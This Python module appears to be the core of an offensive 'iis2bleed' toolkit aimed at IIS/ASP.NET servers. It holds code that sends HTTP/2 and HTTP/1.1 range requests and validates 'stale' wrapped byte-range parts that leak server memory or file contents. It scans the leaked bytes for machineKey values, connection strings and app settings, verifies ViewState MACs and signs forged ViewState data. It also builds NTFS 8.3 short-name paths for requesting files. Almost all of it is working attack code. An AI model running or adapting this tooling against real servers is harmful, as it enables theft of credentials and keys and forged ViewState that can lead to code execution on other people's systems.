#!/usr/bin/env python3
"""Core protocol primitives for the iis2bleed toolkit.

HTTP/2 client, HTTP/1.1 fetch, multipart/byteranges parsing, stale-range
validation, secret scanning, and ASP.NET machineKey / ViewState MAC
verification (legacy and Framework45 schemes).
"""

import base64
import binascii
import hashlib
import hmac
import re
import socket
import ssl
import struct
import time

import h2.config
import h2.connection
import h2.events
import h2.exceptions
import h2.settings

USER_AGENT = "iis2bleed-toolkit/4.0"

# ---------------------------------------------------------------------------
# Errors
# ---------------------------------------------------------------------------


class H2Error(Exception):
    """Connection or protocol failure."""


class StreamReset(H2Error):
    """The server reset one stream; the connection usually stays usable."""


# ---------------------------------------------------------------------------
# HTTP/2
# ---------------------------------------------------------------------------


def authority(host, port, tls):
    shown = f"[{host}]" if ":" in host else host
    default = 443 if tls else 80
    return shown if port == default else f"{shown}:{port}"


def open_tcp(host, port, tls, timeout, insecure, alpn=None):
    raw = socket.create_connection((host, port), timeout=timeout)
    raw.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    if not tls:
        return raw
    ctx = ssl.create_default_context()
    if insecure:
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
    if alpn:
        ctx.set_alpn_protocols(alpn)
    return ctx.wrap_socket(raw, server_hostname=host)


class H2Session:
    """Minimal HTTP/2 client session (one stream per request, sequential)."""

    def __init__(self, host, port, tls=True, timeout=15.0, insecure=False,
                 max_body=4 * 1024 * 1024):
        self.host, self.port, self.tls = host, port, tls
        self.timeout, self.insecure = timeout, insecure
        self.max_body = max_body
        self.sock = None
        self.conn = None
        self.connect()

    # -- lifecycle ---------------------------------------------------------
    def connect(self):
        self.close()
        sock = open_tcp(self.host, self.port, self.tls, self.timeout,
                        self.insecure, alpn=["h2"])
        if self.tls and sock.selected_alpn_protocol() != "h2":
            sock.close()
            raise H2Error("target did not negotiate HTTP/2 (ALPN)")
        self.sock = sock
        cfg = h2.config.H2Configuration(client_side=True,
                                        header_encoding="utf-8")
        self.conn = h2.connection.H2Connection(config=cfg)
        self.conn.initiate_connection()
        self.conn.update_settings({h2.settings.SettingCodes.ENABLE_PUSH: 0})
        self._flush()
        self.conn.increment_flow_control_window(2 ** 26)
        self._flush()

    def close(self):
        if self.sock is not None:
            try:
                self.sock.close()
            except OSError:
                pass
            self.sock = None

    def __enter__(self):
        return self

    def __exit__(self, *exc):
        self.close()

    def _flush(self):
        data = self.conn.data_to_send()
        if data:
            self.sock.sendall(data)

    # -- requests ----------------------------------------------------------
    def get(self, path, headers=None):
        """One GET on one stream -> (status, headers, body)."""
        if not path.startswith("/") or "\r" in path or "\n" in path:
            raise ValueError(f"bad request path: {path!r}")
        hdrs = [
            (":method", "GET"),
            (":scheme", "https" if self.tls else "http"),
            (":authority", authority(self.host, self.port, self.tls)),
            (":path", path),
            ("user-agent", USER_AGENT),
            ("accept", "*/*"),
            ("accept-encoding", "identity"),
        ]
        if headers:
            hdrs.extend(headers)

        sid = self.conn.get_next_available_stream_id()
        self.conn.send_headers(sid, hdrs, end_stream=True)
        self._flush()

        status, resp_headers, body = None, {}, bytearray()
        ended = False
        deadline = time.monotonic() + self.timeout
        while not ended:
            remaining = deadline - time.monotonic()
            if remaining <= 0:
                raise H2Error(f"request deadline exceeded: {path}")
            self.sock.settimeout(min(remaining, 0.5))
            try:
                chunk = self.sock.recv(65536)
            except TimeoutError:
                continue
            if not chunk:
                raise H2Error("connection closed by server")
            for event in self.conn.receive_data(chunk):
                if isinstance(event, h2.events.ResponseReceived) and event.stream_id == sid:
                    for name, value in event.headers:
                        if name == ":status":
                            status = int(value)
                        else:
                            resp_headers[name.lower()] = value
                    try:
                        self.conn.increment_flow_control_window(2 ** 24, stream_id=sid)
                    except (h2.exceptions.StreamClosedError,
                            h2.exceptions.NoSuchStreamError):
                        pass
                elif isinstance(event, h2.events.DataReceived):
                    try:
                        self.conn.acknowledge_received_data(
                            event.flow_controlled_length, event.stream_id)
                    except (h2.exceptions.StreamClosedError,
                            h2.exceptions.NoSuchStreamError):
                        pass
                    if event.stream_id == sid:
                        body.extend(event.data)
                        if len(body) > self.max_body:
                            raise H2Error(f"response exceeded {self.max_body} bytes")
                elif isinstance(event, h2.events.StreamEnded) and event.stream_id == sid:
                    ended = True
                elif isinstance(event, h2.events.StreamReset) and event.stream_id == sid:
                    raise StreamReset(
                        f"RST_STREAM 0x{event.error_code:x} on {path}")
                elif isinstance(event, h2.events.ConnectionTerminated):
                    raise H2Error(f"GOAWAY 0x{event.error_code:x}")
            self._flush()
        return status, resp_headers, bytes(body)


# ---------------------------------------------------------------------------
# HTTP/1.1
# ---------------------------------------------------------------------------


def http1_get(host, port, path, tls=True, insecure=False, timeout=10.0,
              max_body=1024 * 1024, headers=None):
    """Single GET over HTTP/1.1. Returns the raw wire response or None."""
    sock = None
    try:
        sock = open_tcp(host, port, tls, timeout, insecure)
        request = [f"GET {path} HTTP/1.1",
                   f"Host: {authority(host, port, tls)}",
                   f"User-Agent: {USER_AGENT}",
                   "Accept-Encoding: identity",
                   "Connection: close"]
        for name, value in (headers or {}).items():
            request.append(f"{name}: {value}")
        sock.sendall(("\r\n".join(request) + "\r\n\r\n").encode())
        buf = bytearray()
        limit = max_body * 2 + 65536
        while True:
            chunk = sock.recv(16384)
            if not chunk:
                break
            buf.extend(chunk)
            if len(buf) > limit:
                return None
    except (OSError, ssl.SSLError):
        return None
    finally:
        if sock is not None:
            try:
                sock.close()
            except OSError:
                pass
    return bytes(buf)


def split_http1(wire, max_body=1024 * 1024):
    """(status, headers, body) from one complete HTTP/1.1 response."""
    head, sep, rest = wire.partition(b"\r\n\r\n")
    if not sep:
        return None, {}, b""
    lines = head.split(b"\r\n")
    try:
        status = int(lines[0].split()[1])
    except (IndexError, ValueError):
        status = None
    headers = {}
    for line in lines[1:]:
        name, colon, value = line.partition(b":")
        if colon:
            headers[name.strip().lower()] = value.strip()

    codings = [c.strip().lower()
               for c in headers.get(b"transfer-encoding", b"").split(b",") if c.strip()]
    if codings and codings[-1].split(b";", 1)[0] == b"chunked":
        body = bytearray()
        pos = 0
        while True:
            eol = rest.find(b"\r\n", pos)
            if eol < 0:
                return status, headers, bytes(body)
            size_text = rest[pos:eol].split(b";", 1)[0].strip()
            if not re.fullmatch(rb"[0-9A-Fa-f]+", size_text or b""):
                return status, headers, bytes(body)
            size = int(size_text, 16)
            pos = eol + 2
            if size == 0:
                return status, headers, bytes(body)
            body.extend(rest[pos:pos + size])
            pos += size + 2
            if len(body) > max_body:
                return status, headers, bytes(body[:max_body])
    length = headers.get(b"content-length")
    if length is not None:
        try:
            return status, headers, rest[:int(length)]
        except ValueError:
            return status, headers, b""
    return status, headers, rest[:max_body]


def http1_page(host, port, path, **kwargs):
    """GET a page and return its decoded body text, or None."""
    wire = http1_get(host, port, path, **kwargs)
    if wire is None:
        return None
    status, _headers, body = split_http1(wire, kwargs.get("max_body", 1024 * 1024))
    if status is None:
        return None
    return body.decode("utf-8", "replace")


# ---------------------------------------------------------------------------
# multipart/byteranges
# ---------------------------------------------------------------------------

_BOUNDARY_RE = re.compile(r'(?:^|;)\s*boundary\s*=\s*(?:"([^"]+)"|([^;,\s]+))',
                          re.IGNORECASE)
_CONTENT_RANGE_RE = re.compile(
    rb"Content-Range:\s*bytes\s+(\d+)-(\d+)/(\d+)", re.IGNORECASE)


class MultipartPart:
    def __init__(self, byte_range, data):
        self.range = byte_range
        self.data = data

    def __repr__(self):
        return f"MultipartPart(range={self.range}, len={len(self.data)})"


def parse_byte_ranges(body, content_type):
    """Parts of a multipart/byteranges body, or None if it isn't one."""
    match = _BOUNDARY_RE.search(content_type or "")
    if not match:
        return None
    delimiter = b"--" + (match.group(1) or match.group(2)).encode()
    parts = []
    for segment in body.split(delimiter):
        seg = segment[2:] if segment.startswith(b"\r\n") else segment
        if not seg.strip(b"\r\n"):
            continue
        if seg.startswith(b"--") and not seg[2:].strip(b" \t\r\n"):
            continue  # closing delimiter
        if seg.endswith(b"\r\n"):
            seg = seg[:-2]
        head, sep, data = seg.partition(b"\r\n\r\n")
        if not sep:
            return None
        cr = _CONTENT_RANGE_RE.search(head)
        byte_range = tuple(int(x) for x in cr.groups()) if cr else None
        parts.append(MultipartPart(byte_range, data))
    return parts


class NotStale(Exception):
    """The response does not carry the exact stale-count signature."""

    def __init__(self, reason, evidence):
        super().__init__(reason)
        self.reason = reason
        self.evidence = evidence


def sha256_hex(data):
    return hashlib.sha256(data).hexdigest()


def validate_stale_part(parts, requested_start, vehicle, response_body):
    """Require the exact request-bound stale-count response.

    Returns (stale_part, evidence); raises NotStale otherwise.
    """
    size = len(vehicle)
    evidence = {
        "requested_start": requested_start,
        "vehicle_total": size,
        "vehicle_sha256": sha256_hex(vehicle),
        "response_body_length": len(response_body),
        "response_sha256": sha256_hex(response_body),
        "wrapped_range_seen": any(
            p.range and p.range[1] < p.range[0] for p in (parts or [])),
    }
    if not parts or len(parts) != 2:
        raise NotStale("expected exactly two multipart parts", evidence)

    public = vehicle[requested_start:]
    public_hash = sha256_hex(public)
    normal, stale = parts
    evidence.update({
        "expected_public_length": len(public),
        "expected_public_sha256": public_hash,
        "part1_length": len(normal.data),
        "part1_sha256": sha256_hex(normal.data),
    })
    if normal.range != (requested_start, size - 1, size):
        raise NotStale("part 1 range is not request-bound", evidence)
    if normal.data != public:
        raise NotStale("part 1 does not match vehicle[N:]", evidence)
    evidence.update({
        "stale_part_index": 1,
        "stale_range": stale.range,
        "stale_part_length": len(stale.data),
    })
    if stale.range != (requested_start,
                       (requested_start - 2) % (2 ** 64), size):
        raise NotStale("part 2 is not the exact wrapped request range", evidence)
    if len(stale.data) != size:
        raise NotStale("wrapped part length does not equal vehicle size", evidence)
    if stale.data[:len(public)] != public:
        raise NotStale("wrapped part prefix does not match vehicle[N:]", evidence)
    evidence["stale_public_prefix_sha256"] = public_hash
    return stale, evidence


# ---------------------------------------------------------------------------
# Secret scanning
# ---------------------------------------------------------------------------

SECRET_PATTERNS = [
    ("machineKeyElement", re.compile(rb"<machineKey[^>]{0,512}>", re.IGNORECASE | re.DOTALL), 0),
    ("validationKey", re.compile(rb'validationKey\s*=\s*"([0-9a-fA-F]{40,300})"', re.IGNORECASE), 1),
    ("decryptionKey", re.compile(rb'decryptionKey\s*=\s*"([0-9a-fA-F]{16,300})"', re.IGNORECASE), 1),
    ("connectionString", re.compile(rb'connectionString\s*=\s*"([^"]{4,2048})"', re.IGNORECASE), 1),
    ("web.config", re.compile(rb"<configuration[^\n]{0,120}>", re.IGNORECASE), 0),
    ("configSource", re.compile(rb'configSource\s*=\s*"([^"]{1,200})"', re.IGNORECASE), 1),
    ("appSetting", re.compile(rb'<add\s+key="([^"]{1,128})"\s+value="([^"]{1,512})"', re.IGNORECASE), 0),
]


def scan_secrets(blob):
    hits = []
    for name, pattern, group in SECRET_PATTERNS:
        for match in pattern.finditer(blob):
            hits.append({"name": name,
                         "value": match.group(group) if group else match.group(0),
                         "offset": match.start(),
                         "end": match.end()})
    return hits


def extract_file_regions(blob, marker, max_gap=8, max_regions=8):
    """Printable regions around each marker occurrence."""
    regions = []
    for match in re.finditer(re.escape(marker), blob):
        lo, hi = match.start(), match.end()
        gap = 0
        while lo > 0 and gap < max_gap:
            byte = blob[lo - 1]
            if (9 <= byte <= 13) or (32 <= byte < 127) or byte >= 160:
                gap = 0
                lo -= 1
            else:
                gap += 1
        gap = 0
        while hi < len(blob) and gap < max_gap:
            byte = blob[hi]
            if (9 <= byte <= 13) or (32 <= byte < 127) or byte >= 160:
                gap = 0
                hi += 1
            else:
                gap += 1
        regions.append(blob[lo:hi])
        if len(regions) >= max_regions:
            break
    return regions


# ---------------------------------------------------------------------------
# machineKey / ViewState MAC
# ---------------------------------------------------------------------------

MAC_ALGORITHMS = {
    "SHA1": (hashlib.sha1, 20),
    "HMACSHA256": (hashlib.sha256, 32),
    "HMACSHA384": (hashlib.sha384, 48),
    "HMACSHA512": (hashlib.sha512, 64),
    "MD5": (hashlib.md5, 16),
}

VIEWSTATE_FIELD_RE = re.compile(r'id="__VIEWSTATE"\s+value="([^"]*)"', re.IGNORECASE)
GENERATOR_FIELD_RE = re.compile(
    r'id="__VIEWSTATEGENERATOR"\s+value="([0-9A-Fa-f]{1,8})"', re.IGNORECASE)

# Purpose string used by System.Web for the hidden-field client state persister.
CLIENT_STATE_PURPOSE = b"WebForms.HiddenFieldPageStatePersister.ClientState"


def key_modifiers(generator_hex):
    """Candidate MAC key modifiers for the legacy ViewState scheme."""
    value = int(generator_hex, 16)
    signed = value - (1 << 32) if value >= (1 << 31) else value
    return [
        ("generator-le32", struct.pack("<I", value)),
        ("generator-be32", struct.pack(">I", value)),
        ("decimal-utf16", str(value).encode("utf-16-le")),
        ("signed-decimal-utf16", str(signed).encode("utf-16-le")),
        ("empty", b""),
    ]


def _writer_string(text):
    """BinaryWriter.Write(string): 7-bit length prefix + UTF-8."""
    encoded = text.encode("utf-8")
    prefix = bytearray()
    length = len(encoded)
    while length >= 0x80:
        prefix.append((length & 0x7F) | 0x80)
        length >>= 7
    prefix.append(length)
    return bytes(prefix) + encoded


def counter_mode_kdf(master_key, label, context, length, prf=hashlib.sha512):
    """NIST SP 800-108 counter-mode KDF (as used by ASP.NET 4.5+)."""
    out = b""
    counter = 1
    bits = struct.pack(">I", length * 8)
    while len(out) < length:
        out += hmac.new(master_key,
                        struct.pack(">I", counter) + label + b"\x00" + context + bits,
                        prf).digest()
        counter += 1
    return out[:length]


def page_purpose_contexts(page_path):
    """(name, context bytes) pairs for a page's specific purpose."""
    path = page_path.split("?", 1)[0]
    directory, _, leaf = path.rpartition("/")
    directory = directory or "/"
    type_name = leaf.replace(".", "_")
    contexts = []
    for transform in (str.upper, lambda v: v):
        contexts.append((
            f"{transform(directory)}|{transform(type_name)}",
            _writer_string("TemplateSourceDirectory: " + transform(directory))
            + _writer_string("Type: " + transform(type_name)),
        ))
    contexts.append(("none", b""))
    return contexts


def verify_viewstate(viewstate_b64, validation_key_hex, generator_hex, page_path):
    """Return the matching MAC scheme dict, or None.

    Tries the legacy scheme (master key + generator modifier) first, then the
    Framework45 scheme (SP800-108 purpose-derived key over the ciphertext).
    """
    try:
        raw = base64.b64decode(viewstate_b64, validate=True)
        master = bytes.fromhex(validation_key_hex)
    except (ValueError, binascii.Error):
        return None

    if generator_hex:
        for alg, (ctor, mac_len) in MAC_ALGORITHMS.items():
            if len(raw) <= mac_len:
                continue
            data, observed = raw[:-mac_len], raw[-mac_len:]
            for label, modifier in key_modifiers(generator_hex):
                if hmac.compare_digest(
                        hmac.new(master, data + modifier, ctor).digest(), observed):
                    return {"compatibility_mode": "Framework20SP1/SP2",
                            "validation_algorithm": alg,
                            "mac_key_modifier": label,
                            "viewstate_bytes": len(raw),
                            "viewstate_encrypted": False,
                            "mac_hex": observed.hex()}

    lengths = [len(master)] + [n for n in (32, 64) if n != len(master)]
    derived = []
    for context_name, context in page_purpose_contexts(page_path):
        for length in lengths:
            for prf in (hashlib.sha512, hashlib.sha256):
                derived.append((context_name, length,
                                f"SP800-108-CTR/HMAC{prf().name.upper()}",
                                counter_mode_kdf(master, CLIENT_STATE_PURPOSE,
                                                 context, length, prf)))
    for alg, (ctor, mac_len) in MAC_ALGORITHMS.items():
        if len(raw) <= mac_len:
            continue
        data, observed = raw[:-mac_len], raw[-mac_len:]
        for context_name, length, kdf, key in derived:
            if hmac.compare_digest(hmac.new(key, data, ctor).digest(), observed):
                return {"compatibility_mode": "Framework45",
                        "validation_algorithm": alg,
                        "kdf": kdf,
                        "derived_key_bytes": length,
                        "purpose_context": context_name,
                        "viewstate_bytes": len(raw),
                        "viewstate_encrypted": True,
                        "mac_hex": observed.hex()}
    return None


def sign_viewstate(data, master_key, generator_hex, page_path, scheme):
    """MAC `data` the way the server will check it. Returns (mac, info)."""
    alg = scheme["validation_algorithm"]
    ctor = MAC_ALGORITHMS[alg][0]
    if scheme["compatibility_mode"].startswith("Framework20"):
        for label, modifier in key_modifiers(generator_hex):
            if label == scheme["mac_key_modifier"]:
                return (hmac.new(master_key, data + modifier, ctor).digest(),
                        {"scheme": "legacy", "modifier": label, "algorithm": alg})
        raise ValueError(f"unknown modifier {scheme['mac_key_modifier']}")
    contexts = dict(page_purpose_contexts(page_path))
    context = contexts[scheme["purpose_context"]]
    prf = hashlib.sha512 if "SHA512" in scheme["kdf"] else hashlib.sha256
    derived = counter_mode_kdf(master_key, CLIENT_STATE_PURPOSE, context,
                               scheme["derived_key_bytes"], prf)
    return (hmac.new(derived, data, ctor).digest(),
            {"scheme": "framework45", "kdf": scheme["kdf"],
             "purpose_context": scheme["purpose_context"], "algorithm": alg})


_MACHINE_KEY_RE = re.compile(rb"<machineKey\b[^>]{0,2048}>", re.IGNORECASE | re.DOTALL)


def assess_machine_keys(blob):
    """Structural assessment of machineKey elements in leaked bytes."""
    assessments = []
    for match in _MACHINE_KEY_RE.finditer(blob):
        tag = match.group(0)
        val = re.search(rb'\bvalidationKey\s*=\s*"([^"]+)"', tag, re.IGNORECASE)
        dec = re.search(rb'\bdecryptionKey\s*=\s*"([^"]+)"', tag, re.IGNORECASE)
        vv = val.group(1) if val else b""
        dv = dec.group(1) if dec else b""
        explicit_v = bool(re.fullmatch(rb"[0-9a-fA-F]{40,128}", vv))
        explicit_d = bool(re.fullmatch(
            rb"(?:[0-9a-fA-F]{16}|[0-9a-fA-F]{32}|[0-9a-fA-F]{48}|[0-9a-fA-F]{64})", dv))
        assessments.append({
            "offset": match.start(),
            "element_seen": True,
            "explicit_validation_key_candidate": explicit_v,
            "explicit_decryption_key_candidate": explicit_d,
            "explicit_key_pair_candidate": explicit_v and explicit_d,
            "application_path_validated": False,
            "key_validation_succeeded": False,
            "rce_ready": False,
        })
    return assessments


# ---------------------------------------------------------------------------
# 8.3 short names
# ---------------------------------------------------------------------------

_INVALID_83 = re.compile(r"[^A-Za-z0-9_!#$%&(){}@^`~']")


def short_name(basename, index=1):
    """NTFS 8.3 short name for a file name (index for collisions)."""
    base, _, ext = basename.partition(".")
    base = _INVALID_83.sub("", base).upper()
    ext = ext.upper()
    if index == 1 and 1 <= len(base) <= 8 and 0 < len(ext) <= 3:
        return f"{base}.{ext}" if ext else base
    base = base[:6] if len(base) > 8 else base
    ext = ext[:3]
    return f"{base}~{index}.{ext}" if ext else f"{base}~{index}"


def file_request_candidates(path, indexes=range(1, 10)):
    """Short-name candidates for a file, then the real name."""
    path = "/" + path.lstrip("/")
    directory, _, basename = path.rpartition("/")
    out, seen = [], set()
    for index in indexes:
        candidate = f"{directory}/{short_name(basename, index)}".replace("//", "/")
        if candidate not in seen:
            seen.add(candidate)
            out.append(candidate)
    if path not in seen:
        out.append(path)
    return out
